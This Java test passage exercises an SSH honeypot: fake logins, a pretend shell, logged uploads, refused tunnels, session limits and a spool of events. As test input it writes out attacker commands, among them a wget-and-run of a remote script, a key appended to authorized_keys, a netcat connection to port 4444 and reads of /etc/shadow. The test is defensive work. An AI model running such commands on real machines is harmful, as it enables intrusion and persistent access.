package be.elevenways.hohenheim.server.trap;

import be.elevenways.protoblast.common.time.Now;
import be.elevenways.protoblast.common.time.Pace;
import be.elevenways.protoblast.diagnostic.DigestAlgorithm;
import be.elevenways.protoblast.common.net.IpRangeSet;
import be.elevenways.protoblast.common.net.IpRanges;
import be.elevenways.zenit.sftp.server.SshHostKey;
import org.apache.sshd.client.SshClient;
import org.apache.sshd.client.channel.AbstractClientChannel;
import org.apache.sshd.client.channel.ChannelExec;
import org.apache.sshd.client.channel.ChannelShell;
import org.apache.sshd.client.channel.ClientChannelEvent;
import org.apache.sshd.client.session.ClientSession;
import org.apache.sshd.common.SshConstants;
import org.apache.sshd.common.config.keys.KeyUtils;
import org.apache.sshd.common.config.keys.PublicKeyEntry;
import org.apache.sshd.common.keyprovider.KeyIdentityProvider;
import org.apache.sshd.common.session.ConnectionService;
import org.apache.sshd.common.util.buffer.Buffer;
import org.apache.sshd.common.util.net.SshdSocketAddress;
import org.apache.sshd.sftp.client.SftpClient;
import org.apache.sshd.sftp.client.SftpClientFactory;
import org.checkerframework.checker.nullness.qual.NonNull;
import org.checkerframework.checker.nullness.qual.Nullable;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.classfile.ClassFile;
import java.lang.classfile.ClassModel;
import java.lang.classfile.constantpool.ClassEntry;
import java.lang.classfile.constantpool.MemberRefEntry;
import java.lang.classfile.constantpool.PoolEntry;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.NetworkInterface;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.KeyPair;
import java.time.Duration;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Deque;
import java.util.EnumSet;
import java.util.List;
import java.util.Random;
import java.util.Set;
import java.util.TreeSet;
import java.util.concurrent.Callable;
import java.util.stream.Stream;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.catchThrowable;

/**
 * The SSH trap as a guesser meets it, with a real SSH client: let in at a guess, shown a pretend server, everything
 * written to the spool, nothing run, fetched, connected to or kept, and each limit ending what passes it.
 * {@link SshTrapSealLiveTest} proves the unit it runs in.
 *
 * AIDEV-NOTE: each guesser comes from a loopback address of its own, so the counts per address are real ones.
 *
 * @author Jelle De Loecker
 * @since  0.10.0
 */
class SshTrapJourneyTest {

    private static final Duration WAIT = Duration.ofSeconds(15);
    private static final String HERE = "127.0.0.1";
    private static final String OURS = "127.0.0.99";
    private static final String KEY_LINE =
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPlantedPlantedPlantedPlantedPlantedPlant bot@x";

    @TempDir
    private Path folder;
    private Path state;
    private Path spool;
    private SshClient client;
    private TrapMain.@Nullable Running trap;
    private int guesser = 10;

    @BeforeEach
    void setUp() throws IOException {
        this.state = Files.createDirectory(this.folder.resolve("state"));
        this.spool = Files.createDirectory(this.folder.resolve("spool"));
        this.client = SshClient.setUpDefaultClient();
        this.client.setKeyIdentityProvider(KeyIdentityProvider.EMPTY_KEYS_PROVIDER);
        this.client.setServerKeyVerifier((session, address, key) -> true);
        this.client.start();
    }

    @AfterEach
    void tearDown() throws IOException {
        Now.setOffset(Duration.ZERO);
        this.client.stop();
        this.stop();
    }

    @Test
    void aGuesserIsLetInShownAPretendServerAndWrittenDown() throws Exception {
        this.start(TrapLimits.DESIGNED);
        String address = this.newGuesser();

        // 1. Let in at a password between the 2nd and 5th try, never at the first, whatever the connection.
        int tried = 0;
        ClientSession session = null;
        while (session == null) {
            tried++;
            assertThat(tried).as("step 1: let in by the fifth try").isLessThanOrEqualTo(5);
            session = this.tries(address, "root", "guess" + tried);
        }
        assertThat(tried).as("step 1: never at the first").isGreaterThanOrEqualTo(2);
        String password = "guess" + tried;
        assertThat(session.getServerVersion()).as("step 1: the made-up server's version")
            .isEqualTo("SSH-2.0-OpenSSH_9.2p1 Debian-2+deb12u3");

        // 2. It answers like a small server, from memory; what it does not know is not found.
        assertThat(this.runs(session, "id")).isEqualTo("0|uid=0(root) gid=0(root) groups=0(root)\n");
        assertThat(this.runs(session, "cd /tmp && pwd; cat /proc/cpuinfo | grep name | wc -l"))
            .as("step 2: lists and pipes").isEqualTo("0|/tmp\n2\n");
        assertThat(this.runs(session, "echo $(whoami) \"$HOME\" '$HOME' `nproc`; false || echo -ne 'a\\x41\\n'"))
            .as("step 2: quotes, variables and substitutions").isEqualTo("0|root /root $HOME 2\naA\n");
        assertThat(this.runs(session, "/bin/busybox ECCHI")).isEqualTo("127|ECCHI: applet not found\n");
        assertThat(this.runs(session, "nmap -p 22 x")).isEqualTo("127|-bash: nmap: command not found\n");
        assertThat(this.runs(session, "for i in 1 2; do id; done"))
            .isEqualTo("2|-bash: syntax error near unexpected token `for'\n");

        // 3. A fetch is noted and pretended; what it "saved" is there and runs nothing.
        assertThat(this.runs(session, "cd /tmp; wget -q http://203.0.113.9/x.sh -O x; chmod 777 x; ./x; ls -l x"))
            .as("step 3: the file is there and is no program").startsWith("0|")
            .contains("cannot execute binary file").contains("-rwxr-xr-x");
        // 4. A key planted is noted; so is where a connection was wanted to.
        assertThat(this.runs(session, "echo '" + KEY_LINE + "' >> ~/.ssh/authorized_keys; nc 203.0.113.7 4444"))
            .isEqualTo("1|nc: connect: Connection timed out\n");

        // 5. Three ways of sending a file: each counted, hashed and dropped.
        byte[] sent = new byte[70_000];
        new Random(7).nextBytes(sent);
        assertThat(this.runs(session, "cat > /tmp/one", sent)).isEqualTo("0|");
        byte[] header = ("C0755 " + sent.length + " two\n").getBytes(StandardCharsets.US_ASCII);
        byte[] scp = new byte[header.length + sent.length + 1];
        System.arraycopy(header, 0, scp, 0, header.length);
        System.arraycopy(sent, 0, scp, header.length, sent.length);
        assertThat(this.runs(session, "scp -t /tmp", scp)).as("step 5: scp hears it was taken")
            .isEqualTo("0|\0\0\0");
        try (SftpClient sftp = SftpClientFactory.instance().createSftpClient(session)) {
            try (OutputStream file = sftp.write("/tmp/three")) {
                file.write(sent);
            }
            assertThat(sftp.stat("/tmp/three").getSize()).as("step 5: it seems to be there").isEqualTo(sent.length);
            List<String> names = new ArrayList<>();
            sftp.readDir("/tmp").forEach(entry -> names.add(entry.getFilename()));
            assertThat(names).as("step 5: one session sees one set of files").contains("one", "three", "x");
            try (InputStream back = sftp.read("/etc/hostname")) {
                assertThat(new String(back.readAllBytes(), StandardCharsets.UTF_8)).isEqualTo("files01\n");
            }
        }

        // 6. Traffic is passed on neither way; agent, screen and tunnel are refused. All of it is noted.
        try (ServerSocket elsewhere = new ServerSocket(0, 1, InetAddress.getByName(HERE))) {
            SshdSocketAddress target = new SshdSocketAddress(HERE, elsewhere.getLocalPort());
            ClientSession open = session;
            assertThat(catchThrowable(() -> open.createDirectTcpipChannel(new SshdSocketAddress(HERE, 1), target)
                .open().verify(WAIT))).as("step 6: no connection onwards").isNotNull();
            assertThat(catchThrowable(() -> open.startRemotePortForwarding(
                new SshdSocketAddress("0.0.0.0", 8080), target))).as("step 6: no port opened here").isNotNull();
            try (Tunnel tunnel = new Tunnel()) {
                session.getService(ConnectionService.class).registerChannel(tunnel);
                assertThat(catchThrowable(() -> tunnel.open().verify(WAIT))).as("step 6: no tunnel").isNotNull();
            }
            try (ChannelExec exec = session.createExecChannel("sleep 1")) {
                exec.setAgentForwarding(true);
                exec.open().verify(WAIT);
                Buffer screen = session.createBuffer(SshConstants.SSH_MSG_CHANNEL_REQUEST);
                screen.putUInt(exec.getRecipient());
                screen.putString("x11-req");
                screen.putBoolean(false);
                session.writePacket(screen);
                exec.waitFor(EnumSet.of(ClientChannelEvent.CLOSED), WAIT);
            }
            elsewhere.setSoTimeout(200);
            assertThat(catchThrowable(elsewhere::accept)).as("step 6: nobody connected there")
                .isInstanceOf(SocketTimeoutException.class);
        }
        session.close(false).await(WAIT);

        // 7. Typed in a terminal: echoed, a mistake rubbed out, an arrow skipped, and left with exit.
        try (ClientSession again = this.tries(address, "root", password)) {
            assertThat(again).as("step 7: the same password lets it in at once").isNotNull();
            ByteArrayOutputStream seen = new ByteArrayOutputStream();
            try (ChannelShell shell = again.createShellChannel()) {
                shell.setOut(seen);
                shell.setErr(seen);
                shell.open().verify(WAIT);
                OutputStream keys = shell.getInvertedIn();
                this.until(() -> seen.toString(StandardCharsets.UTF_8).endsWith("# "), "the prompt");
                // A person waits for each key's echo; the arrow has none, so it goes with the next key.
                for (String key : new String[] {"u", "n", "x", "\u007f", "a", "\u001b[Am", "e", "\r"}) {
                    int before = seen.size();
                    keys.write(key.getBytes(StandardCharsets.UTF_8));
                    keys.flush();
                    this.until(() -> seen.size() > before, "a key is answered");
                }
                keys.write("echo caf\u00e9\u001b[31m\rexit 3\r".getBytes(StandardCharsets.UTF_8));
                keys.flush();
                shell.waitFor(EnumSet.of(ClientChannelEvent.CLOSED), WAIT);
                assertThat(shell.getExitStatus()).as("step 7: the status it left with").isEqualTo(3);
            }
            assertThat(seen.toString(StandardCharsets.UTF_8)).as("step 7: greeted, echoed and answered")
                .contains("Linux files01").contains("root@files01:~# unx\b \bame\r\nLinux\r\n").contains("caf\u00e9");
        }

        // 8. After a restart the trap still knows whom it let in, and nobody else gets in with that password.
        this.stop();
        this.start(TrapLimits.DESIGNED);
        assertThat(this.tries(address, "root", "other")).as("step 8: another password is wrong").isNull();
        try (ClientSession again = this.tries(address, "root", password)) {
            assertThat(again).as("step 8: its own still opens").isNotNull();
        }
        assertThat(this.tries(this.newGuesser(), "root", password)).as("step 8: not for another address").isNull();

        // 9. A key is noted and never accepted, however often it is offered.
        KeyPair key = SshHostKey.ofFile(this.folder.resolve("a-key"));
        String keys = this.newGuesser();
        for (int i = 0; i < 6; i++) {
            assertThat(this.offers(keys, key)).as("step 9: a key opens nothing").isFalse();
        }

        // 10. Ours are not taken at all, and nothing is written of them.
        try (Socket ours = new Socket(HERE, this.trap.port(), InetAddress.getByName(OURS), 0)) {
            ours.setSoTimeout((int) WAIT.toMillis());
            assertThat(ours.getInputStream().read()).as("step 10: closed without a word").isEqualTo(-1);
        }
        this.stop();

        // 11. The spool holds it all, in order, as Hohenheim reads it.
        List<TrapSpoolReader.Entry> entries = this.entries();
        List<TrapEvent> first = entries.stream().filter(entry -> entry.address().equals(address))
            .map(TrapSpoolReader.Entry::event).toList();
        assertThat(entries).as("step 11: ours are not in it").noneMatch(entry -> entry.address().equals(OURS));
        assertThat(first).as("step 11: names and passwords, and which one let it in")
            .startsWith(new TrapEvent.Password("root", "guess1", false))
            .contains(new TrapEvent.Password("root", password, true));
        assertThat(first).as("step 11: what was wanted").contains(
            new TrapEvent.Wanted(TrapEvent.Want.FETCH, "http://203.0.113.9/x.sh"),
            new TrapEvent.Wanted(TrapEvent.Want.CONNECT, "nc 203.0.113.7 4444"),
            new TrapEvent.Wanted(TrapEvent.Want.LISTEN, "0.0.0.0:8080"),
            new TrapEvent.Wanted(TrapEvent.Want.TUNNEL, ""), new TrapEvent.Wanted(TrapEvent.Want.AGENT, ""),
            new TrapEvent.Wanted(TrapEvent.Want.X11, ""));
        assertThat(first).as("step 11: the planted key")
            .contains(new TrapEvent.Planted("/root/.ssh/authorized_keys", KEY_LINE));
        String hash = DigestAlgorithm.SHA_256.hex(sent);
        assertThat(first).as("step 11: each upload by its size and digest").contains(
            new TrapEvent.Upload(TrapEvent.Way.SHELL, "/tmp/one", sent.length, hash, true),
            new TrapEvent.Upload(TrapEvent.Way.SCP, "two", sent.length, hash, true),
            new TrapEvent.Upload(TrapEvent.Way.SFTP, "/tmp/three", sent.length, hash, true));
        TrapEvent.Line typed = first.stream().filter(TrapEvent.Line.class::isInstance).map(TrapEvent.Line.class::cast)
            .filter(line -> line.text().equals("uname")).findFirst().orElseThrow();
        assertThat(typed.answer()).as("step 11: a line with its answer").isEqualTo("Linux\n");
        assertThat(typed.pieces()).as("step 11: it came key by key").isGreaterThan(1);
        assertThat(first.getLast()).as("step 11: and the end of the session").isInstanceOfSatisfying(
            TrapEvent.Ended.class, ended -> assertThat(ended.why()).isEqualTo(TrapEvent.End.LEFT));
        assertThat(entries).extracting(TrapSpoolReader.Entry::event).as("step 11: the offered key")
            .contains(new TrapEvent.Key("root", "ssh-ed25519", KeyUtils.getFingerPrint(key.getPublic()),
                PublicKeyEntry.toString(key.getPublic())));

        // 12. On disk there is the spool and the trap's own state, plain printable lines, and no file anybody sent.
        try (Stream<Path> all = Files.walk(this.folder)) {
            assertThat(all.filter(Files::isRegularFile).map(file -> file.getFileName().toString()))
                .as("step 12: nothing else was written")
                .allMatch(name -> name.startsWith("trap-") || Set.of("secret", "logins.jsonl", "host-key", "a-key")
                    .contains(name));
        }
        for (Path file : TrapSpool.files(this.spool)) {
            for (byte b : Files.readAllBytes(file)) {
                assertThat(b == '\n' || b >= 0x20 && b < 0x7f).as("step 12: printable, whatever was typed").isTrue();
            }
        }
        String line = Files.readAllLines(TrapSpool.files(this.spool).getFirst()).getFirst();
        assertThat(line).as("step 12: the format, version 1").matches("\\{\"v\":1,\"at\":\"[^\"]+Z\","
            + "\"session\":\"[^\"]+\",\"address\":\"" + address + "\",\"kind\":\"password\","
            + "\"name\":\"root\",\"password\":\"guess1\",\"accepted\":false}");
    }

    /** Nothing the pretend server says names the machine it runs on, us, or what we run. */
    @Test
    void thePretendServerNamesNothingOfOurs() throws Exception {
        this.start(TrapLimits.DESIGNED);
        ClientSession session = this.letIn(this.newGuesser(), "admin");
        StringBuilder said = new StringBuilder(session.getServerVersion());
        for (String line : new String[] {
            "id; whoami; hostname; hostname -I; uname -a; uptime; w; who; last; free; df; ps; top",
            "ip a; ifconfig; netstat -an; ss -ltn; lspci; dmesg; lscpu; nproc; env; pwd; date; arch; mount; history",
            "cat /etc/passwd /etc/hosts /etc/hostname /etc/resolv.conf /etc/os-release /etc/issue /etc/crontab",
            "cat /proc/cpuinfo /proc/meminfo /proc/version /proc/mounts /proc/uptime /etc/shadow /etc/debian_version",
            "ls -la / /etc /home /root /opt /srv /var /usr/local /tmp ~",
            "apt install x; systemctl; crontab -l; busybox",
            "cat /etc/hohenheim /opt/hohenheim/hohenheim.db /var/lib/hohenheim-trap/door; which java"}) {
            said.append(this.runs(session, line).replace(line, ""));
        }
        session.close(true);
        String all = said.toString().replace("/etc/hohenheim", "").replace("/opt/hohenheim/hohenheim.db", "")
            .replace("/var/lib/hohenheim-trap/door", "");
        assertThat(all).as("it did answer").contains("files01").contains("10.0.2.15");
        List<String> ours = new ArrayList<>(List.of("hohenheim", "zenit", "elevenways", "11ways", "java", "mina",
            "debian-13", "trixie", "OpenSSH_10", System.getProperty("os.version"), System.getProperty("user.home"),
            this.folder.toString(), InetAddress.getLocalHost().getHostName()));
        NetworkInterface.networkInterfaces().flatMap(NetworkInterface::inetAddresses)
            .filter(address -> !address.isLoopbackAddress()).forEach(address -> ours.add(address.getHostAddress()));
        for (String name : ours) {
            assertThat(all).as("nothing of ours: " + name).doesNotContainIgnoringCase(name);
        }
    }

    @Test
    void theLimitsAreTheDesignedOnes() {
        assertThat(TrapLimits.DESIGNED).isEqualTo(new TrapLimits(Duration.ofMinutes(10), 200, 65_536, 1_048_576, 3,
            50, 20, Duration.ofDays(30), 1_073_741_824L, 8_388_608L));
    }

    @Test
    void aSessionEndsAtItsTimeItsLinesAndItsLongestLine() throws Exception {
        TrapLimits few = new TrapLimits(Duration.ofSeconds(2), 3, 1000, 5000, 3, 50, 20, Duration.ofDays(30),
            1_000_000, 100_000);
        this.start(few);
        String address = this.newGuesser();

        // 1. The fourth line of three ends it.
        ClientSession lines = this.letIn(address, "root");
        for (int i = 0; i < 3; i++) {
            assertThat(this.runs(lines, "echo " + i)).isEqualTo("0|" + i + "\n");
        }
        this.runs(lines, "echo 4");
        this.ends(lines, TrapEvent.End.LINES);

        // 2. A line longer than the longest ends it, kept as far as that.
        ClientSession longest = this.letIn(this.newGuesser(), "root");
        this.runs(longest, "echo " + "x".repeat(2000));
        this.ends(longest, TrapEvent.End.LINE_LENGTH);
        assertThat(this.events(TrapEvent.Line.class)).as("step 2: kept cut")
            .anyMatch(line -> line.cut() && line.text().length() == 1000);
        ClientSession typed = this.letIn(this.newGuesser(), "root");
        try (ChannelShell shell = typed.createShellChannel()) {
            shell.setOut(OutputStream.nullOutputStream());
            shell.open().verify(WAIT);
            shell.getInvertedIn().write("y".repeat(2000).getBytes(StandardCharsets.US_ASCII));
            shell.getInvertedIn().flush();
            this.ends(typed, TrapEvent.End.LINE_LENGTH);
        }

        ClientSession script = this.letIn(this.newGuesser(), "root");
        this.runs(script, "sh", ("id\n" + "z".repeat(2000)).getBytes(StandardCharsets.US_ASCII));
        this.ends(script, TrapEvent.End.LINE_LENGTH);

        // 3. An upload past the largest ends it, counted as far as that.
        for (String command : new String[] {"cat > /tmp/x", "scp -t /tmp"}) {
            ClientSession upload = this.letIn(this.newGuesser(), "root");
            byte[] sent = new byte[9000];
            byte[] scp = "C0644 9000 x\n".getBytes(StandardCharsets.US_ASCII);
            System.arraycopy(scp, 0, sent, 0, command.startsWith("scp") ? scp.length : 0);
            this.runs(upload, command, sent);
            this.ends(upload, TrapEvent.End.UPLOAD_SIZE);
        }
        ClientSession sftpUpload = this.letIn(this.newGuesser(), "root");
        try (SftpClient sftp = SftpClientFactory.instance().createSftpClient(sftpUpload);
                SftpClient.CloseableHandle file = sftp.open("/tmp/x", SftpClient.OpenMode.Write,
                    SftpClient.OpenMode.Create)) {
            sftp.write(file, 0, new byte[9000]);
        } catch (IOException ended) {
            assertThat(ended).as("step 3: the client hears it end").isNotNull();
        }
        this.ends(sftpUpload, TrapEvent.End.UPLOAD_SIZE);
        assertThat(this.events(TrapEvent.Upload.class)).as("step 3: three uploads, none whole").hasSize(3)
            .allMatch(upload -> upload.bytes() == 5000 && !upload.whole());

        // 4. Idle or not, its time ends it, and what still ran for it stops.
        this.ends(this.letIn(this.newGuesser(), "root"), TrapEvent.End.TIME);
        ClientSession busy = this.letIn(this.newGuesser(), "root");
        String sleeps = "sleep 5; ".repeat(10).strip();
        this.runs(busy, sleeps);
        this.ends(busy, TrapEvent.End.TIME);
        this.until(() -> this.events(TrapEvent.Line.class).stream().anyMatch(line -> line.text().equals(sleeps)),
            "the ten sleeps stop with the session");
    }

    @Test
    void anAddressAndEverybodyTogetherHaveSoManySessions() throws Exception {
        this.start(new TrapLimits(Duration.ofMinutes(1), 200, 1000, 5000, 2, 3, 4, Duration.ofDays(30), 1_000_000,
            100_000));
        String address = this.newGuesser();
        ClientSession one = this.letIn(address, "root");
        String password = this.accepted(address);

        // 1. Two of an address, three of everybody; the next is closed though its password was right.
        ClientSession two = this.tries(address, "root", password);
        assertThat(two).as("step 1: the second of two").isNotNull();
        assertThat(this.stays(this.tries(address, "root", password))).as("step 1: the third of two").isFalse();
        ClientSession other = this.letIn(this.newGuesser(), "root");
        String late = this.newGuesser();
        for (int i = 1; i <= 5; i++) {
            assertThat(this.stays(this.tries(late, "root", "p" + i))).as("step 1: the fourth of three").isFalse();
        }
        assertThat(this.events(TrapEvent.TurnedAway.class)).extracting(TrapEvent.TurnedAway::limit)
            .as("step 1: why, each").containsExactly(TrapEvent.Limit.SESSIONS_OF_ADDRESS, TrapEvent.Limit.SESSIONS);

        // 2. A place is free again once a session ended; four sign-ins of a day are all there are.
        other.close(true);
        for (ClientSession session : new ClientSession[] {one, two}) {
            session.close(true);
        }
        this.waitForEnds(3);
        for (int i = 3; i <= 4; i++) {
            try (ClientSession again = this.tries(address, "root", password)) {
                assertThat(this.stays(again)).as("step 2: sign-in %s of four", i).isTrue();
            }
        }
        assertThat(this.tries(address, "root", password)).as("step 2: the fifth is a wrong password").isNull();
        Now.setOffset(Duration.ofHours(25));
        try (ClientSession tomorrow = this.tries(address, "root", password)) {
            assertThat(tomorrow).as("step 2: a day later it is let in again").isNotNull();
        }
    }

    @Test
    void theSpoolNeverPassesItsSizeOrItsAge() throws Exception {
        TrapLimits small = new TrapLimits(Duration.ofMinutes(1), 200, 1000, 5000, 3, 50, 20, Duration.ofDays(30),
            20_000, 4_000);
        // 1. Written far past its size: the oldest goes, the newest stays, the folder never holds more.
        try (TrapSpool written = new TrapSpool(this.spool, small)) {
            for (int i = 0; i < 200; i++) {
                written.write("s", "192.0.2.1", new TrapEvent.Wanted(TrapEvent.Want.FETCH, "u" + i + "x".repeat(300)));
                assertThat(this.spoolBytes()).as("step 1: after line %s", i).isLessThanOrEqualTo(20_000);
            }
            TrapSpoolReader.Page page = TrapSpoolReader.read(this.spool, null, 1000);
            assertThat(page.entries().getLast().event()).as("step 1: the newest is there").isInstanceOfSatisfying(
                TrapEvent.Wanted.class, last -> assertThat(last.target()).startsWith("u199x"));

            // 2. A reader goes on where it stopped, and is told when what it stopped in is gone.
            TrapSpoolReader.Page part = TrapSpoolReader.read(this.spool, null, 2);
            assertThat(part.more()).as("step 2: there is more").isTrue();
            TrapSpoolReader.Page rest = TrapSpoolReader.read(this.spool, part.next(), 1000);
            assertThat(part.entries().size() + rest.entries().size()).as("step 2: nothing twice, nothing missed")
                .isEqualTo(page.entries().size());
            assertThat(TrapSpoolReader.read(this.spool, rest.next(), 10).entries()).as("step 2: and then nothing")
                .isEmpty();
            for (int i = 0; i < 100; i++) {
                written.write("s", "192.0.2.1", new TrapEvent.Wanted(TrapEvent.Want.FETCH, "x".repeat(300)));
            }
            assertThat(TrapSpoolReader.read(this.spool, part.next(), 1).lost()).as("step 2: a gap is said").isTrue();

            // 3. Thirty days later the old is gone, whether or not anything new came.
            Now.setOffset(Duration.ofDays(31));
            written.forget();
            assertThat(TrapSpool.files(this.spool)).as("step 3: nothing older than it is kept").isEmpty();
            written.write("s", "192.0.2.1", new TrapEvent.TurnedAway(TrapEvent.Limit.SESSIONS));
        }

        // 4. What is not of this format is counted, never skipped in silence; a link is never followed.
        Path file = TrapSpool.files(this.spool).getFirst();
        String good = Files.readString(file);
        Files.writeString(file, good + good.replace("\"v\":1", "\"v\":2") + good.replace("turned_away", "novelty")
            + "{broken\n" + "half a li");
        Path secret = Files.writeString(this.folder.resolve("secret-file"), good);
        Files.createSymbolicLink(this.spool.resolve("trap-999999999999999.jsonl"), secret);
        TrapSpoolReader.Page page = TrapSpoolReader.read(this.spool, null, 100);
        assertThat(page.entries()).as("step 4: the one line it knows").hasSize(1);
        assertThat(page.unreadable()).as("step 4: three it does not").isEqualTo(3);
    }

    /**
     * No class the trap runs names a way to start a program, open a connection, load code or reach a device: every
     * class it refers to is on this list, and what of Hohenheim it refers to is read the same way.
     *
     * AIDEV-NOTE: a list of what is allowed, so a new use of anything else is red until somebody looked at it.
     */
    @Test
    void noClassOfTheTrapCanStartAProgramOrOpenAConnection() throws Exception {
        Set<String> packages = Set.of("java/lang", "java/lang/invoke", "java/lang/runtime", "java/io", "java/nio",
            "java/nio/charset", "java/nio/file", "java/security", "java/time", "java/time/format", "java/util",
            "java/util/concurrent", "java/util/function", "java/util/stream",
            "org/checkerframework/checker/nullness/qual");
        Set<String> forbidden = Set.of("java/lang/ProcessBuilder", "java/lang/Process", "java/lang/ProcessHandle",
            "java/lang/Runtime", "java/lang/ClassLoader", "java/lang/Module", "java/lang/ModuleLayer",
            "java/util/ServiceLoader");
        Set<String> system = Set.of("out", "exit", "arraycopy", "nanoTime");
        Set<String> classes = Set.of("be/elevenways/protoblast/common/Blast",
            "be/elevenways/protoblast/common/dry/Dry", "be/elevenways/protoblast/common/thread/JobRunner",
            "be/elevenways/protoblast/common/thread/JobRunner$CallerContext",
            "be/elevenways/protoblast/common/thread/ScheduledJob", "be/elevenways/protoblast/common/time/Now",
            "be/elevenways/protoblast/common/time/Pace", "be/elevenways/protoblast/common/util/BlastString",
            "be/elevenways/protoblast/common/cache/Cache", "be/elevenways/protoblast/common/cache/Cache$ValueTest",
            "be/elevenways/protoblast/diagnostic/AtomicFiles", "be/elevenways/protoblast/diagnostic/DigestAlgorithm",
            "be/elevenways/protoblast/common/net/IpRangeSet", "be/elevenways/protoblast/common/net/IpRanges",
            "be/elevenways/protoblast/common/net/IpRanges$Range");
        Deque<String> unread = new ArrayDeque<>();
        Path own = Path.of(TrapMain.class.getProtectionDomain().getCodeSource().getLocation().toURI());
        try (Stream<Path> files = Files.list(own.resolve(TrapMain.class.getPackageName().replace('.', '/')))) {
            files.map(file -> own.relativize(file).toString()).filter(name -> name.endsWith(".class"))
                .map(name -> name.substring(0, name.length() - ".class".length())).forEach(unread::add);
        }
        assertThat(unread).as("the trap's classes are found").hasSizeGreaterThan(20);
        Set<String> read = new TreeSet<>(unread);
        Set<String> wrong = new TreeSet<>();
        while (!unread.isEmpty()) {
            String name = unread.pop();
            ClassModel model;
            try (InputStream bytes = TrapMain.class.getClassLoader().getResourceAsStream(name + ".class")) {
                model = ClassFile.of().parse(bytes.readAllBytes());
            }
            for (PoolEntry entry : model.constantPool()) {
                if (entry instanceof MemberRefEntry member && member.owner().asInternalName().equals("java/lang/System")
                        && !system.contains(member.name().stringValue())) {
                    wrong.add(name + " -> System." + member.name().stringValue());
                }
                if (!(entry instanceof ClassEntry named)) {
                    continue;
                }
                String to = named.asInternalName();
                to = to.startsWith("[") ? to.replaceAll("^\\[+L?|;$", "") : to;
                if (to.length() == 1) {
                    continue;
                }
                if (to.startsWith("be/elevenways/hohenheim/")) {
                    if (read.add(to)) {
                        unread.add(to);
                    }
                } else if (!classes.contains(to) && !to.startsWith("be/elevenways/zenit/sftp/server/Ssh")
                        && (forbidden.contains(to)
                            || !packages.contains(to.substring(0, Math.max(0, to.lastIndexOf('/')))))) {
                    wrong.add(name + " -> " + to);
                }
            }
        }
        assertThat(wrong).as("references outside the list").isEmpty();
        assertThat(read).as("of Hohenheim only the trap and the spelling of addresses")
            .allMatch(name -> name.startsWith("be/elevenways/hohenheim/server/trap/")
                || name.equals("be/elevenways/hohenheim/server/security/IpLiterals"));
    }

    // --- the guesser ---

    private void start(@NonNull TrapLimits limits) throws Exception {
        this.trap = TrapMain.start("0.0.0.0", 0, IpRangeSet.of(List.of(IpRanges.Range.of(OURS, 32))), this.state,
            this.spool, limits);
    }

    private void stop() throws IOException {
        TrapMain.Running running = this.trap;
        this.trap = null;
        if (running != null) {
            running.stop();
        }
    }

    private @NonNull String newGuesser() {
        return "127.0.1." + this.guesser++;
    }

    private @NonNull ClientSession connect(@NonNull String from, @NonNull String name) throws IOException {
        return this.client.connect(name, new InetSocketAddress(HERE, this.trap.port()),
            new InetSocketAddress(from, 0)).verify(WAIT).getSession();
    }

    /** @return the signed-in session, null when the password was refused */
    private @Nullable ClientSession tries(@NonNull String from, @NonNull String name, @NonNull String password)
            throws IOException {
        ClientSession session = this.connect(from, name);
        session.addPasswordIdentity(password);
        try {
            session.auth().verify(WAIT);
            return session;
        } catch (IOException refused) {
            if (!session.isAuthenticated()) {
                session.close(true);
                return null;
            }
            return session;
        }
    }

    private boolean offers(@NonNull String from, @NonNull KeyPair key) throws IOException {
        try (ClientSession session = this.connect(from, "root")) {
            session.addPublicKeyIdentity(key);
            return catchThrowable(() -> session.auth().verify(WAIT)) == null;
        }
    }

    private @NonNull ClientSession letIn(@NonNull String from, @NonNull String name) throws IOException {
        for (int i = 1; i <= 5; i++) {
            ClientSession session = this.tries(from, name, "p" + i);
            if (session != null) {
                return session;
            }
        }
        throw new AssertionError("not let in after five tries");
    }

    /** @return the password an address was let in with, by the spool */
    private @NonNull String accepted(@NonNull String address) throws IOException {
        return this.entries().stream().filter(entry -> entry.address().equals(address))
            .map(TrapSpoolReader.Entry::event).filter(TrapEvent.Password.class::isInstance)
            .map(TrapEvent.Password.class::cast).filter(TrapEvent.Password::accepted).findFirst().orElseThrow()
            .password();
    }

    private @NonNull String runs(@NonNull ClientSession session, @NonNull String line) throws IOException {
        return this.runs(session, line, new byte[0]);
    }

    /** @return the exit status and everything said, {@code status|text}; what a limit cut off is just missing */
    private @NonNull String runs(@NonNull ClientSession session, @NonNull String line, byte @NonNull [] sent)
            throws IOException {
        ByteArrayOutputStream said = new ByteArrayOutputStream();
        try (ChannelExec exec = session.createExecChannel(line)) {
            exec.setOut(said);
            exec.setErr(said);
            try {
                exec.open().verify(WAIT);
                exec.getInvertedIn().write(sent);
                exec.getInvertedIn().close();
            } catch (IOException ended) {
                assertThat(session.isClosing() || session.isClosed() || exec.isClosing()).isTrue();
            }
            exec.waitFor(EnumSet.of(ClientChannelEvent.CLOSED), WAIT);
            return exec.getExitStatus() + "|" + said.toString(StandardCharsets.UTF_8);
        }
    }

    /** @return whether somebody signed in and is answered; the trap may close before the client heard it signed in */
    private boolean stays(@Nullable ClientSession session) {
        if (session == null) {
            return false;
        }
        try {
            return this.runs(session, "echo here").equals("0|here\n");
        } catch (IOException | RuntimeException ended) {
            return false;
        }
    }

    /** The session is closed by the trap, for that reason. */
    private void ends(@NonNull ClientSession session, TrapEvent.@NonNull End why) throws Exception {
        assertThat(session.waitFor(EnumSet.of(ClientSession.ClientSessionEvent.CLOSED), WAIT))
            .as("ended by the trap: %s", why).contains(ClientSession.ClientSessionEvent.CLOSED);
        this.waitForEnds(this.ended + 1);
        assertThat(this.events(TrapEvent.Ended.class).getLast().why()).isEqualTo(why);
    }

    private int ended;

    /** Waits until the spool tells of so many ended sessions. */
    private void waitForEnds(int count) throws Exception {
        this.until(() -> this.events(TrapEvent.Ended.class).size() >= count, count + " sessions ended");
        this.ended = count;
    }

    private void until(@NonNull Callable<Boolean> holds, @NonNull String what) throws Exception {
        Now.Deadline deadline = Now.deadline(WAIT);
